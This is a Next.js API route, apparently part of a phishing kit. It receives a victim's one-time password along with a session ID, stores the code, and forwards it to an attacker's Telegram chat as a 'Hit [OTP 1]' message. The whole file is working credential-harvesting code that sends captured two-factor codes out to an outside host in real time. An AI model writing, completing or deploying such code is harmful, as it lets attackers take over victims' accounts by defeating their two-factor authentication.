import { NextResponse } from 'next/server';
import { sessions } from '../step1/route';

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();
    if (!sessions[sessionId]) return NextResponse.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].otp1 = otp1;

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `📱 *Hit [OTP 1]*\n🆔 ID: \`${sessionId}\`\n🔢 Code 1: \`${otp1}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
